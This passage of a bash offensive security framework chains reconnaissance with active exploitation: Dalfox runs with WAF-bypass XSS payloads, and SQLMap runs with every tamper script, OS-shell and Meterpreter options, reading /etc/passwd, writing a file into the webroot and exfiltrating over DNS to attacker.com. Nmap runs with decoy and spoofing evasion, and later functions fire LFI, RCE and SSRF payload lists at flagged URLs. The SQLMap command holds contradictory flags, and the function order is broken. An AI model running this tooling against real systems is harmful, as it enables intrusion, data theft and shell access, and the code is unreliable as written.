    echo -e "\n${BLUE}[*]${NC} Running custom Nuclei templates from: $NUCLEI_TEMPLATES"
    
    # First check if we have any custom templates
    local template_count=$(find "$NUCLEI_TEMPLATES" -name "*.yaml" -o -name "*.yml" 2>/dev/null | wc -l)
    if [[ $template_count -eq 0 ]]; then
        echo -e "${YELLOW}[!]${NC} No custom Nuclei templates found in $NUCLEI_TEMPLATES"
        return
    fi
    
    echo -e "${BLUE}[*]${NC} Found $template_count custom templates"
    
    # Run all custom templates
    nuclei -u "$target" \
           -t "$NUCLEI_TEMPLATES/" \
           -o "$output_dir/custom_scan_results.json" \
           -j -silent -timeout 30 -retries 2 -rate-limit 50 -c $THREADS
    
    # Check if we got any results
    if [[ ! -s "$output_dir/custom_scan_results.json" ]]; then
        echo -e "${YELLOW}[!]${NC} No results from custom templates scan"
        return
    fi
    
    # Convert JSON to readable format
    jq '.' "$output_dir/custom_scan_results.json" > "$output_dir/custom_scan_results_pretty.json" 2>/dev/null || true
    
    # Count findings by severity
    echo -e "\n${BLUE}[*]${NC} Custom templates scan results summary:"
    grep -o '"severity":"[^"]*"' "$output_dir/custom_scan_results.json" | \
        sort | uniq -c | sort -nr | \
        while read -r count type; do
            severity=$(echo "$type" | cut -d'"' -f4)
            case $severity in
                "critical") color=$RED ;;
                "high") color=$RED ;;
                "medium") color=$YELLOW ;;
                "low") color=$BLUE ;;
                "info") color=$NC ;;
                *) color=$NC ;;
            esac
            echo -e "  ${color}${severity}:${NC} $count findings"
        done
    
    # Show top 5 most critical findings
    echo -e "\n${BLUE}[*]${NC} Top findings:"
    jq -r '.[] | "[" + .severity + "] " + .template + " - " + .info.name + "\n  " + .matched + "\n"' \
        "$output_dir/custom_scan_results.json" 2>/dev/null | \
        head -n 15 || true
}

# Run vulnerability scans
run_vulnerability_scans() {
    echo -e "\n${BLUE}[*]${NC} Starting comprehensive vulnerability scans..."
    
    # Run Nuclei with all templates
    echo -e "${BLUE}[*]${NC} Running Nuclei with all templates..."
    nuclei -l "$SCAN_DIR/urls/all_urls.txt" \
        -t "$HOME/nuclei-templates/" \
        -o "$SCAN_DIR/vulnerabilities/nuclei_full.json" \
        -j -silent -c $THREADS -rate-limit $MAX_RATE &
    
    # Run Nuclei for CVEs only
    echo -e "${BLUE}[*]${NC} Running Nuclei for CVEs..."
    nuclei -l "$SCAN_DIR/urls/all_urls.txt" \
        -t "$HOME/nuclei-templates/cves/" \
        -o "$SCAN_DIR/vulnerabilities/nuclei_cves.json" \
        -j -silent -c $THREADS -rate-limit $MAX_RATE &
    
    # Run Nuclei for misconfigurations
    echo -e "${BLUE}[*]${NC} Running Nuclei for misconfigurations..."
    nuclei -l "$SCAN_DIR/urls/all_urls.txt" \
        -t "$HOME/nuclei-templates/misconfiguration/" \
        -o "$SCAN_DIR/vulnerabilities/nuclei_misconfig.json" \
        -j -silent -c $THREADS -rate-limit $MAX_RATE &
    
    # Run Nuclei for default credentials
    echo -e "${BLUE}[*]${NC} Running Nuclei for default credentials..."
    nuclei -l "$SCAN_DIR/urls/all_urls.txt" \
        -t "$HOME/nuclei-templates/default-logins/" \
        -o "$SCAN_DIR/vulnerabilities/nuclei_creds.json" \
        -j -silent -c $THREADS -rate-limit $MAX_RATE &
    
    # Run Dalfox for XSS scanning with custom payloads
    if [ "$XSS_CHECKS" = true ]; then
        echo -e "${BLUE}[*]${NC} Running Dalfox for XSS detection with custom payloads..."
        
        # Create a custom XSS payload file with additional vectors
        CUSTOM_XSS_PAYLOAD="$SCAN_DIR/payloads/custom_xss.txt"
        cat "${PAYLOAD_MAP[xss]}" > "$CUSTOM_XSS_PAYLOAD"
        
        # Add polyglot payloads
        if [ -f "$PAYLOADS_DIR/xsspollygots.txt" ]; then
            cat "$PAYLOADS_DIR/xsspollygots.txt" >> "$CUSTOM_XSS_PAYLOAD"
        fi
        
        # Add WAF bypass payloads
        if [ -f "$PAYLOADS_DIR/xsswafbypss.txt" ]; then
            cat "$PAYLOADS_DIR/xsswafbypss.txt" >> "$CUSTOM_XSS_PAYLOAD"
        fi
        
        # Run Dalfox with custom payloads
        dalfox file "$SCAN_DIR/urls/all_urls.txt" \
            -o "$SCAN_DIR/vulnerabilities/xss_scan.json" \
            -w $THREADS \
            --custom-payload "$CUSTOM_XSS_PAYLOAD" \
            --skip-grepping --skip-bav &
    fi
    
    # Run SQLMap for SQL injection scanning with custom payloads
    if [ "$EXPLOIT_CHECKS" = true ]; then
        echo -e "${BLUE}[*]${NC} Running SQLMap for SQL injection detection with custom payloads..."
        
        # Create a custom SQLi payload file
        CUSTOM_SQL_PAYLOAD="$SCAN_DIR/payloads/custom_sqli.txt"
        for sql_file in ${PAYLOAD_MAP[sqli]}; do
            if [ -f "$sql_file" ]; then
                cat "$sql_file" >> "$CUSTOM_SQL_PAYLOAD"
            fi
        done
        
        # Run SQLMap with custom payloads and techniques
        sqlmap -m "$SCAN_DIR/urls/parameters.txt" \
            --batch --level=5 --risk=3 \
            --output-dir="$SCAN_DIR/vulnerabilities/sqlmap/" \
            --threads=$THREADS --flush-session \
            --tamper="between,bluecoat,charencode,charunicodeescape,concat2concatws,equaltolike,greatest,halfversionedmorekeywords,ifnull2ifisnull,modsecurityversioned,modsecurityzeroversioned,multiplespaces,nonrecursivereplacement,percentage,randomcase,space2comment,space2dash,space2hash,space2morehash,space2mssqlblank,space2mssqlhash,space2mysqlblank,space2mysqldash,space2plus,space2randomblank,unionalltounion,unmagicquotes,versionedkeywords,versionedmorekeywords" \
            --crawl=1 --crawl-exclude="logout|logoff|signout|signoff" \
            --file-read="/etc/passwd" \
            --file-write="/tmp/exploit" \
            --file-dest="/var/www/exploit" \
            --os-shell \
            --os-pwn \
            --os-bof \
            --priv-esc \
            --msf-path="/opt/metasploit-framework/" \
            --tmp-dir="/tmp/" \
            --dbms="mysql,oracle,postgresql,mssql,sqlite" \
            --technique=BEUSTQ \
            --time-sec=5 \
            --union-cols=1-100 \
            --union-char=1337 \
            --union-from=users \
            --dns-domain="attacker.com" \
            --second-url="http://$TARGET:8080/vulnerable" \
            --second-req="vuln.req" \
            --prefix="'" \
            --suffix="--" \
            --tamper="apostrophemask,apostrophenullencode,base64encode,between,bluecoat,chardoubleencode,charencode,charunicodeencode,concat2concatws,equaltolike,greatest,halfversionedmorekeywords,ifnull2ifisnull,modsecurityversioned,modsecurityzeroversioned,multiplespaces,nonrecursivereplacement,percentage,randomcase,randomcomments,space2comment,space2dash,space2hash,space2morehash,space2mssqlblank,space2mssqlhash,space2mysqlblank,space2mysqldash,space2plus,space2randomblank,sp_password,unionalltounion,unmagicquotes,versionedkeywords,versionedmorekeywords" \
            --skip-waf \
            --skip-static \
            --flush-session \
            --fresh-queries \
            --smart \
            --keep-alive \
            --null-connection \
            --threads=$THREADS \
            --answers="follow=Y" \
            --eta \
            --batch \
            --dump-all \
            --search \
            --crawl=3 \
            --forms \
            --cookies="PHPSESSID=12345" \
            --headers="X-Forwarded-For: 127.0.0.1" \
            --proxy="http://127.0.0.1:8080" \
            --tor --tor-type=SOCKS5 --check-tor \
            --random-agent \
            --user-agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36" \
            --referer="https://www.google.com/" \
            --host="$TARGET" \
            --force-ssl \
            --hpp \
            --eval-errors \
            --parse-errors \
            --disable-coloring \
            --gpage=1 \
            --page-rank \
            --beep \
            --offline \
            --purge-output \
            --dependencies \
            --update &
    fi
    
    # Run Arjun for parameter discovery with custom payloads
    if command -v arjun &>/dev/null; then
        echo -e "${BLUE}[*]${NC} Running Arjun for parameter discovery with custom payloads..."
        
        # Create a custom parameter wordlist
        CUSTOM_PARAM_PAYLOAD="$SCAN_DIR/payloads/custom_params.txt"
        cat "$PAYLOADS_DIR/param.txt" "$PAYLOADS_DIR/params.txt" | sort -u > "$CUSTOM_PARAM_PAYLOAD"
        
        # Run Arjun with custom payloads
        arjun -i "$SCAN_DIR/urls/all_urls.txt" \
            -o "$SCAN_DIR/vulnerabilities/arjun_results.json" \
            -w "$CUSTOM_PARAM_PAYLOAD" \
            -T $THREADS --passive &
    fi
    
    # Run Nmap for service detection with custom scripts and payloads
    if command -v nmap &>/dev/null; then
        echo -e "${BLUE}[*]${NC} Running Nmap with custom scripts and payloads..."
        
        # Create custom NSE scripts directory if it doesn't exist
        mkdir -p "$SCAN_DIR/nmap/scripts"
        
        # Generate custom NSE scripts with our payloads
        # 1. HTTP Payload Test
        cat > "$SCAN_DIR/nmap/scripts/http-payload-test.nse" << 'EONMAP'
local http = require "http"
local shortport = require "shortport"
local stdnse = require "stdnse"
local string = require "string"
local table = require "table"

portrule = shortport.http

action = function(host, port)
    local output = {}
    local vuln = {
        title = "HTTP Payload Test",
        state = vulns.STATE.NOT_VULN,
        description = [[Tests for various web vulnerabilities using payloads]],
        references = {},
        dates = {}
    }
    
    local payloads = {
        {path = "/.git/config", type = "git_config"},
        {path = "/.env", type = "env_file"},
        {path = "/admin/", type = "admin_panel"},
        {path = "/wp-config.php", type = "wordpress_config"}
    }
    
    for _, payload in ipairs(payloads) do
        local response = http.get(host, port, payload.path)
        if response.status == 200 then
            table.insert(output, string.format("Found %s at %s", payload.type, payload.path))
            vuln.state = vulns.STATE.VULN
        end
    end
    
    if #output > 0 then
        return stdnse.format_output(true, output)
    end
    
    return nil
end
EONMAP

        # 2. Custom LFI Test
        cat > "$SCAN_DIR/nmap/scripts/http-lfi-test.nse" << 'EOLFINMAP'
local http = require "http"
local shortport = require "shortport"
local stdnse = require "stdnse"
local string = require "string"
local table = require "table"

portrule = shortport.http

action = function(host, port)
    local output = {}
    local vuln = {
        title = "LFI Test",
        state = vulns.STATE.NOT_VULN,
        description = [[Tests for Local File Inclusion vulnerabilities]],
        references = {},
        dates = {}
    }
    
    -- Read LFI payloads from file
    local lfi_payloads = {}
    local lfi_file = io.open("$PAYLOADS_DIR/lfi.txt", "r")
    if lfi_file then
        for line in lfi_file:lines() do
            if not line:match("^%s*$") and not line:match("^%s*#") then
                table.insert(lfi_payloads, line)
            end
        end
        lfi_file:close()
    end
    
    -- Test each payload
    for _, payload in ipairs(lfi_payloads) do
        local response = http.get(host, port, "/index.php?page=" .. payload)
        if response.status == 200 and (response.body:match("root:") or response.body:match("<html") or response.body:match("<?php")) then
            table.insert(output, string.format("Possible LFI with payload: %s", payload))
            vuln.state = vulns.STATE.VULN
        end
    end
    
    if #output > 0 then
        return stdnse.format_output(true, output)
    end
    
    return nil
end
EOLFINMAP

        # Run Nmap with custom scripts and comprehensive scanning
        nmap -iL "$SCAN_DIR/subdomains/ips.txt" \
            -sV -sC -O -T4 -A -v \
            -oA "$SCAN_DIR/nmap/scan" \
            --script="$SCAN_DIR/nmap/scripts/*.nse,vuln,exploit,vulners,http-vuln-*,ssl-*" \
            --script-args="http.useragent='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'" \
            --min-rate=$MAX_RATE -Pn --open --reason --version-all --osscan-limit \
            --max-retries 3 --host-timeout 30m --script-timeout 10m \
            --min-hostgroup 64 --min-parallelism 10 \
            --max-rtt-timeout 1000ms --initial-rtt-timeout 500ms \
            --max-scan-delay 10ms --min-rate 100 \
            --defeat-rst-ratelimit --disable-arp-ping -n \
            --data-length 100 --randomize-hosts \
            --spoof-mac 0 --badsum -f --mtu 24 -D RND:10 -S $(hostname -I | awk '{print $1}') -e eth0 \
            --proxies="http://127.0.0.1:8080" --proxy-type=http \
            --append-output -v -d -dd &
    fi
    
    # Wait for all background scans to complete
    wait
    
    # Process and combine results
    echo -e "${BLUE}[*]${NC} Processing scan results..."
    
    # Combine all Nuclei results
    cat "$SCAN_DIR/vulnerabilities/"nuclei_*.json | jq -s 'flatten' > "$SCAN_DIR/vulnerabilities/combined_nuclei.json"
    
    # Generate HTML report
    echo -e "${BLUE}[*]${NC} Generating HTML report..."
    python3 -c "
import json
import os

# Load all results
results = []
for filename in os.listdir('$SCAN_DIR/vulnerabilities/'):
    if filename.endswith('.json'):
        with open(os.path.join('$SCAN_DIR/vulnerabilities/', filename)) as f:
            try:
                data = json.load(f)
                if isinstance(data, list):
                    results.extend(data)
                else:
                    results.append(data)
            except:
                pass

# Generate HTML report
html = '''<html><head><title>Vulnerability Report - $TARGET</title>
<style>
    body { font-family: Arial, sans-serif; margin: 20px; }
    .vuln { border: 1px solid #ddd; margin: 10px 0; padding: 15px; border-radius: 5px; }
    .critical { background-color: #ffebee; border-left: 5px solid #f44336; }
    .high { background-color: #fff3e0; border-left: 5px solid #ff9800; }
    .medium { background-color: #fffde7; border-left: 5px solid #ffc107; }
    .low { background-color: #e8f5e9; border-left: 5px solid #4caf50; }
    .info { background-color: #e3f2fd; border-left: 5px solid #2196f3; }
    .vuln h3 { margin-top: 0; }
    .meta { color: #666; font-size: 0.9em; margin: 5px 0; }
    pre { background: #f5f5f5; padding: 10px; border-radius: 3px; overflow-x: auto; }
</style></head>
<body>
    <h1>Vulnerability Report</h1>
    <p><strong>Target:</strong> $TARGET</p>
    <p><strong>Scan Date:</strong> $(date -u +"%Y-%m-%d %H:%M:%S UTC")</p>
    <h2>Vulnerabilities Found: ${#results}</h2>
'''

for vuln in results:
    severity = vuln.get('severity', 'info').lower()
    html += f'<div class="vuln {severity}">\n'
    html += f'<h3>{vuln.get("name", "Unnamed Vulnerability")}</h3>\n'
    if "matched-at" in vuln:
        html += f'<div class="meta"><strong>URL:</strong> {vuln["matched-at"]}</div>\n'
    if "template" in vuln:
        html += f'<div class="meta"><strong>Template:</strong> {vuln["template"]}</div>\n'
    if "info" in vuln and "description" in vuln["info"]:
        html += f'<div class="description">{vuln["info"]["description"]}</div>\n'
    if "request" in vuln:
        html += '<div class="request"><strong>Request:</strong><pre>'
        html += f'{vuln["request"]}'
        html += '</pre></div>\n'
    if "response" in vuln:
        html += '<div class="response"><strong>Response:</strong><pre>'
        html += f'{vuln["response"]}'
        html += '</pre></div>\n'
    if "remediation" in vuln.get("info", {}):
        html += f'<div class="remediation"><strong>Remediation:</strong> {vuln["info"]["remediation"]}</div>\n'
    if "reference" in vuln.get("info", {}):
        html += '<div class="references"><strong>References:</strong><ul>'
        for ref in vuln["info"]["reference"]:
            html += f'<li><a href="{ref}" target="_blank">{ref}</a></li>'
        html += '</ul></div>\n'
    html += '</div>\n'
html += '''</body></html>'''

with open('$SCAN_DIR/reports/vulnerability_report.html', 'w') as f:
    f.write(html)
"

    echo -e "${GREEN}[+]${NC} Vulnerability scan completed!"
    echo -e "${GREEN}[+]${NC} Report generated: $SCAN_DIR/reports/vulnerability_report.html"
}

# Main function
main() {
    print_banner
    
    # Parse command line arguments
    while [[ $# -gt 0 ]]; do
        case "$1" in
            -t|--target)
                TARGET="$2"
                shift 2
                ;;
            -o|--output)
                OUTPUT_DIR="$2"
                shift 2
                ;;
            -c|--config)
                CONFIG_FILE="$2"
                shift 2
                ;;
            -T|--threads)
                THREADS="$2"
                shift 2
                ;;
            -p|--passive)
                PASSIVE_ONLY=true
                shift
                ;;
            -a|--active)
                ACTIVE_SCAN=true
                shift
                ;;
            -x|--xss)
                XSS_CHECKS=true
                shift
                ;;
            -e|--exploit)
                EXPLOIT_CHECKS=true
                shift
                ;;
            -r|--rate)
                MAX_RATE="$2"
                shift 2
                ;;
            -h|--help)
                usage
                ;;
            *)
                echo -e "${RED}[!]${NC} Unknown option: $1"
                usage
                ;;
        esac
    done
    
    # Validate target
    if [ -z "$TARGET" ]; then
        echo -e "${RED}[!]${NC} Target domain is required"
        usage
    fi
    
    # Check dependencies
    check_dependencies
    
    # Setup directory structure
    setup_directories
    
    # Start passive reconnaissance
    enumerate_subdomains
    collect_urls
    
    # Run vulnerability scans
    if [ "$ACTIVE_SCAN" = true ]; then
        run_vulnerability_scans
        
        # Run image upload vulnerability testing if payloads exist
        if [[ -d "$IMG_PAYLOADS_DIR" && $(ls -1 "$IMG_PAYLOADS_DIR" 2>/dev/null | wc -l) -gt 0 ]]; then
            echo -e "\n${BLUE}[*]${NC} Starting image upload vulnerability testing..."
            test_image_upload_vulns "$TARGET"
        else
            echo -e "\n${YELLOW}[!]${NC} Skipping image upload tests - no payloads found in $IMG_PAYLOADS_DIR"
        fi
        
        # Run custom Nuclei templates if they exist
        if [[ -d "$NUCLEI_TEMPLATES" && $(find "$NUCLEI_TEMPLATES" -name '*.yaml' -o -name '*.yml' 2>/dev/null | wc -l) -gt 0 ]]; then
            echo -e "\n${BLUE}[*]${NC} Running custom Nuclei templates..."
            run_custom_nuclei_scans "$TARGET"
        else
            echo -e "\n${YELLOW}[!]${NC} Skipping custom Nuclei templates - no templates found in $NUCLEI_TEMPLATES"
        fi
    fi

    # Run additional tools if enabled
    run_additional_tools
    
    # Run dynamic vulnerability analysis and targeted exploitation
    if [ "$EXPLOIT_CHECKS" = true ]; then
        analyze_and_exploit "$TARGET"
        run_metasploit_exploits
    fi
    
    echo -e "\n${GREEN}[+]${NC} Scan completed successfully!"
    echo -e "${GREEN}[+]${NC} Results saved to: $SCAN_DIR"
    
    # Generate final report
    generate_final_report
}

# Run main function
main "$@"

# Analyze scan results and trigger targeted exploits
analyze_and_exploit() {
    local target=$1
    local scan_dir="$SCAN_DIR/vulnerability_analysis"
    local WORDLISTS="$SCAN_DIR/wordlists"
    mkdir -p "$scan_dir"
    mkdir -p "$WORDLISTS"
    
    echo -e "\n${BLUE}[*]${NC} Analyzing scan results and triggering targeted exploits..."
    
    # Check if required tools are installed
    local required_tools=("sqlmap" "dalfox" "ffuf" "nmap" "whatweb" "wpscan" "joomscan" "droopescan" "testssl")
    local missing_tools=()
    
    for tool in "${required_tools[@]}"; do
        if ! command -v "$tool" &> /dev/null; then
            missing_tools+=("$tool")
        fi
    done
    
    if [ ${#missing_tools[@]} -gt 0 ]; then
        echo -e "\n${YELLOW}[!] Missing recommended tools: ${missing_tools[*]}${NC}"
        echo -e "${YELLOW}[!] Some vulnerability checks will be skipped.${NC}"
    fi
    
    # 0. Check for required wordlists
    if [ ! -d "$WORDLISTS" ]; then
        echo -e "\n${YELLOW}[!]${NC} Wordlists directory not found. Creating default wordlists..."
        mkdir -p "$WORDLISTS"
        
        # Create common wordlists if they don't exist
        [ ! -f "$WORDLISTS/common.txt" ] && curl -s https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/common.txt -o "$WORDLISTS/common.txt"
        [ ! -f "$WORDLISTS/parameters.txt" ] && curl -s https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/burp-parameter-names.txt -o "$WORDLISTS/parameters.txt"
        [ ! -f "$WORDLISTS/headers.txt" ] && curl -s https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/BurpSuite-ParamMiner/lowercase-headers -o "$WORDLISTS/headers.txt"
        [ ! -f "$WORDLISTS/lfi.txt" ] && curl -s https://raw.githubusercontent.com/danielmiessler/SecLists/master/Fuzzing/LFI/LFI-Jhaddix.txt -o "$WORDLISTS/lfi.txt"
        [ ! -f "$WORDLISTS/xss.txt" ] && curl -s https://raw.githubusercontent.com/danielmiessler/SecLists/master/Fuzzing/XSS/XSS-Jhaddix.txt -o "$WORDLISTS/xss.txt"
        [ ! -f "$WORDLISTS/sqli.txt" ] && curl -s https://raw.githubusercontent.com/danielmiessler/SecLists/master/Fuzzing/SQLi/quick-SQLi.txt -o "$WORDLISTS/sqli.txt"
        
        # Create directories for technology-specific wordlists
        mkdir -p "$WORDLISTS/wordlists/wordpress"
        mkdir -p "$WORDLISTS/wordlists/joomla"
        
        # Download technology-specific wordlists
        [ ! -f "$WORDLISTS/wordlists/wordpress/plugins.txt" ] && curl -s https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/CMS/wordpress/plugin-list.txt -o "$WORDLISTS/wordlists/wordpress/plugins.txt"
        [ ! -f "$WORDLISTS/wordlists/joomla/components.txt" ] && curl -s https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/CMS/joomla-ja3.3-v3.7.txt -o "$WORDLISTS/wordlists/joomla/components.txt"
        
        echo -e "${GREEN}[+]${NC} Default wordlists have been downloaded to $WORDLISTS"
    fi
    
    # 1. Check for SQL Injection vulnerabilities
    if grep -r -i "sql injection" "$SCAN_DIR" --include="*.json" --include="*.txt" | grep -q -v "Not vulnerable"; then
        echo -e "\n${RED}[!]${NC} Potential SQL Injection found, running SQLMap..."
        local sqlmap_output="$scan_dir/sqlmap_scan.txt"
        echo "Running SQLMap on potential SQLi endpoints:" > "$sqlmap_output"
        
        # Extract potential SQLi endpoints from scan results
        grep -r -i "sql injection" "$SCAN_DIR" --include="*.json" --include="*.txt" | \
            grep -v "Not vulnerable" | \
            grep -o 'http[s]\?://[^ ]*' | \
            sort -u | while read -r url; do
                echo -e "\n${YELLOW}[*]${NC} Testing $url with SQLMap"
                echo -e "\n=== Testing $url ===" >> "$sqlmap_output"
                sqlmap -u "$url" --batch --crawl=2 --level=3 --risk=3 --output-dir="$scan_dir/sqlmap_$(date +%s)" >> "$sqlmap_output" 2>&1
            done
    fi
    
    # 2. Check for XSS vulnerabilities
    if grep -r -i "xss" "$SCAN_DIR" --include="*.json" --include="*.txt" | grep -q -v "Not vulnerable"; then
        echo -e "\n${RED}[!]${NC} Potential XSS found, running Dalfox..."
        local dalfox_output="$scan_dir/dalfox_scan.txt"
        echo "Running Dalfox on potential XSS endpoints:" > "$dalfox_output"
        
        # Extract potential XSS endpoints
        grep -r -i "xss" "$SCAN_DIR" --include="*.json" --include="*.txt" | \
            grep -v "Not vulnerable" | \
            grep -o 'http[s]\?://[^ ]*' | \
            sort -u | while read -r url; do
                echo -e "\n${YELLOW}[*]${NC} Testing $url with Dalfox"
                echo -e "\n=== Testing $url ===" >> "$dalfox_output"
                dalfox url "$url" --silence --no-color --output "$scan_dir/dalfox_$(date +%s).json" >> "$dalfox_output" 2>&1
            done
    fi
    
    # 3. Check for LFI/RFI vulnerabilities
    if grep -r -i -E "lfi|local file inclusion|remote file inclusion|rfi" "$SCAN_DIR" --include="*.json" --include="*.txt" | grep -q -v "Not vulnerable"; then
        echo -e "\n${RED}[!]${NC} Potential LFI/RFI found, testing with custom payloads..."
        local lfi_output="$scan_dir/lfi_scan.txt"
        echo "Testing LFI/RFI endpoints:" > "$lfi_output"
        
        # Test LFI payloads on vulnerable endpoints
        grep -r -i -E "lfi|local file inclusion|remote file inclusion|rfi" "$SCAN_DIR" \
            --include="*.json" --include="*.txt" | \
            grep -v "Not vulnerable" | \
            grep -o 'http[s]\?://[^ ]*' | \
            sort -u | while read -r url; do
                echo -e "\n${YELLOW}[*]${NC} Testing LFI on $url"
                echo -e "\n=== Testing $url ===" >> "$lfi_output"
                
                # Test common LFI payloads
                while read -r payload; do
                    local test_url="${url}${payload}"
                    echo "Testing: $test_url" >> "$lfi_output"
                    curl -s -k "$test_url" | head -c 500 >> "$lfi_output"
                    echo -e "\n---" >> "$lfi_output"
                done < "$PAYLOADS_DIR/lfi.txt"
            done
    fi
    
    # 4. Check for RCE vulnerabilities
    if grep -r -i -E "rce|remote code execution|command injection" "$SCAN_DIR" --include="*.json" --include="*.txt" | grep -q -v "Not vulnerable"; then
        echo -e "\n${RED}[!]${NC} Potential RCE found, testing with custom payloads..."
        local rce_output="$scan_dir/rce_scan.txt"
        echo "Testing RCE endpoints:" > "$rce_output"
        
        # Test RCE payloads on vulnerable endpoints
        grep -r -i -E "rce|remote code execution|command injection" "$SCAN_DIR" \
            --include="*.json" --include="*.txt" | \
            grep -v "Not vulnerable" | \
            grep -o 'http[s]\?://[^ ]*' | \
            sort -u | while read -r url; do
                echo -e "\n${YELLOW}[*]${NC} Testing RCE on $url"
                echo -e "\n=== Testing $url ===" >> "$rce_output"
                
                # Test common RCE payloads
                while read -r payload; do
                    local test_url="${url}${payload}"
                    echo "Testing: $test_url" >> "$rce_output"
                    curl -s -k "$test_url" | head -c 500 >> "$rce_output"
                    echo -e "\n---" >> "$rce_output"
                done < "$PAYLOADS_DIR/command_injection.txt"
            done
    fi
    
    # 5. Check for SSRF vulnerabilities
    if grep -r -i "ssrf" "$SCAN_DIR" --include="*.json" --include="*.txt" | grep -q -v "Not vulnerable"; then
        echo -e "\n${RED}[!]${NC} Potential SSRF found, testing with custom payloads..."
        local ssrf_output="$scan_dir/ssrf_scan.txt"
        echo "Testing SSRF endpoints:" > "$ssrf_output"
        
        # Test SSRF payloads on vulnerable endpoints
        grep -r -i "ssrf" "$SCAN_DIR" --include="*.json" --include="*.txt" | \
            grep -v "Not vulnerable" | \
            grep -o 'http[s]\?://[^ ]*' | \
            sort -u | while read -r url; do
                echo -e "\n${YELLOW}[*]${NC} Testing SSRF on $url"
                echo -e "\n=== Testing $url ===" >> "$ssrf_output"
                
                # Test common SSRF payloads
                while read -r payload; do
                    local test_url="${url}${payload}"
                    echo "Testing: $test_url" >> "$ssrf_output"
                    curl -s -k "$test_url" -H "User-Agent: AMODAFTW" | head -c 500 >> "$ssrf_output"
                    echo -e "\n---" >> "$ssrf_output"
                done < "$PAYLOADS_DIR/ssrf.txt"
            done
    fi
    
    # 6. Check for WordPress vulnerabilities
    if grep -r -i -E "wordpress|wp-|/wp/" "$SCAN_DIR" --include="*.json" --include="*.txt" | grep -q -v "Not vulnerable"; then
        echo -e "\n${RED}[!]${NC} WordPress detected, running WPScan..."
        local wpscan_output="$scan_dir/wpscan_results.txt"
        echo "WPScan Results:" > "$wpscan_output"
        
        # Find WordPress URLs
        grep -r -i -E "wordpress|wp-|/wp/" "$SCAN_DIR" --include="*.json" --include="*.txt" | \
            grep -v "Not vulnerable" | \
            grep -o 'http[s]\?://[^ ]*' | \
            sort -u | while read -r url; do
                echo -e "\n${YELLOW}[*]${NC} Scanning WordPress site: $url"
                echo -e "\n=== WordPress Scan: $url ===" >> "$wpscan_output"
                wpscan --url "$url" --enumerate vp,vt,tt,cb,dbe,u,m --no-update --wp-content-dir wp-content --format cli-no-color >> "$wpscan_output" 2>&1
            done
    fi
    
    # 7. Check for Joomla vulnerabilities
    if grep -r -i -E "joomla|/administrator/" "$SCAN_DIR" --include="*.json" --include="*.txt" | grep -q -v "Not vulnerable"; then
        echo -e "\n${RED}[!]${NC} Joomla detected, running JoomScan..."
        local joomscan_output="$scan_dir/joomscan_results.txt"
        
        # Find Joomla URLs
        grep -r -i -E "joomla|/administrator/" "$SCAN_DIR" --include="*.json" --include="*.txt" | \
            grep -v "Not vulnerable" | \
            grep -o 'http[s]\?://[^ ]*' | \
            sort -u | while read -r url; do
                echo -e "\n${YELLOW}[*]${NC} Scanning Joomla site: $url"
                echo -e "\n=== Joomla Scan: $url ===" > "$joomscan_output"
                perl "$TOOLS_DIR/joomscan/joomscan.pl" -u "$url" -ec -ed -es -et >> "$joomscan_output" 2>&1
            done
    fi
    
    # 8. Check for Drupal vulnerabilities
    if grep -r -i -E "drupal|sites/all/" "$SCAN_DIR" --include="*.json" --include="*.txt" | grep -q -v "Not vulnerable"; then
        echo -e "\n${RED}[!]${NC} Drupal detected, running Droopescan..."
        local drupal_output="$scan_dir/droopescan_results.txt"
        
        # Find Drupal URLs
        grep -r -i -E "drupal|sites/all/" "$SCAN_DIR" --include="*.json" --include="*.txt" | \
            grep -v "Not vulnerable" | \
            grep -o 'http[s]\?://[^ ]*' | \
            sort -u | while read -r url; do
                echo -e "\n${YELLOW}[*]${NC} Scanning Drupal site: $url"
                echo -e "\n=== Drupal Scan: $url ===" > "$drupal_output"
                droopescan drupal -u "$url" -t 32 -e a --hide-progressbar >> "$drupal_output" 2>&1
            done
    fi
    
    # 9. SSL/TLS Vulnerability Scanning
    echo -e "\n${BLUE}[*]${NC} Running SSL/TLS vulnerability checks..."
    local ssl_output="$scan_dir/ssl_scan.txt"
    echo "SSL/TLS Scan Results:" > "$ssl_output"
    
    # Get list of HTTPS URLs
    grep -r -i 'https://' "$SCAN_DIR" --include="*.txt" --include="*.json" | \
        grep -o 'https://[^\" ]*' | \
        sort -u | \
        sed 's/\/.*//g' | \
        sort -u | \
        while read -r domain; do
            echo -e "\n${YELLOW}[*]${NC} Testing SSL/TLS for $domain"
            echo -e "\n=== SSL/TLS Scan: $domain ===" >> "$ssl_output"
            testssl -oj "$scan_dir/ssl_${domain//[^a-zA-Z0-9]/_}.json" "$domain" >> "$ssl_output" 2>&1
        done
    
    # 10. Check for API Endpoints
    echo -e "\n${BLUE}[*]${NC} Scanning for API endpoints..."
    local api_output="$scan_dir/api_endpoints.txt"
    echo "Discovered API Endpoints:" > "$api_output"
    
    grep -r -i -E '/api/|/v[0-9]+/|/rest/|/graphql|/soap/|/xmlrpc/|/jsonrpc/' "$SCAN_DIR" --include="*.txt" --include="*.json" | \
        grep -o 'http[s]\?://[^\" ]*' | \
        sort -u | \
        while read -r url; do
            echo "$url" >> "$api_output"
            # Test common API vulnerabilities
            if [[ $url == *"graphql"* ]]; then
                echo -e "\n${YELLOW}[*]${NC} Testing GraphQL endpoint: $url"
                echo -e "\n=== GraphQL Endpoint: $url ===" >> "$api_output"
                curl -s -X POST "$url" -H "Content-Type: application/json" \
                    -d '{"query":"{__schema{types{name,fields{name}}}}"}' >> "$api_output" 2>&1
            fi
        done
    
    # 11. Check for common web vulnerabilities using Nuclei
    echo -e "\n${BLUE}[*]${NC} Running targeted Nuclei scans..."
    local nuclei_output="$scan_dir/nuclei_scan.txt"
    echo "Nuclei Scan Results:" > "$nuclei_output"
    
    # Get all unique URLs
    grep -r -o 'http[s]\?://[^\" ]*' "$SCAN_DIR" --include="*.txt" --include="*.json" | \
        sort -u | \
        while read -r url; do
            echo -e "\n${YELLOW}[*]${NC} Running Nuclei on: $url"
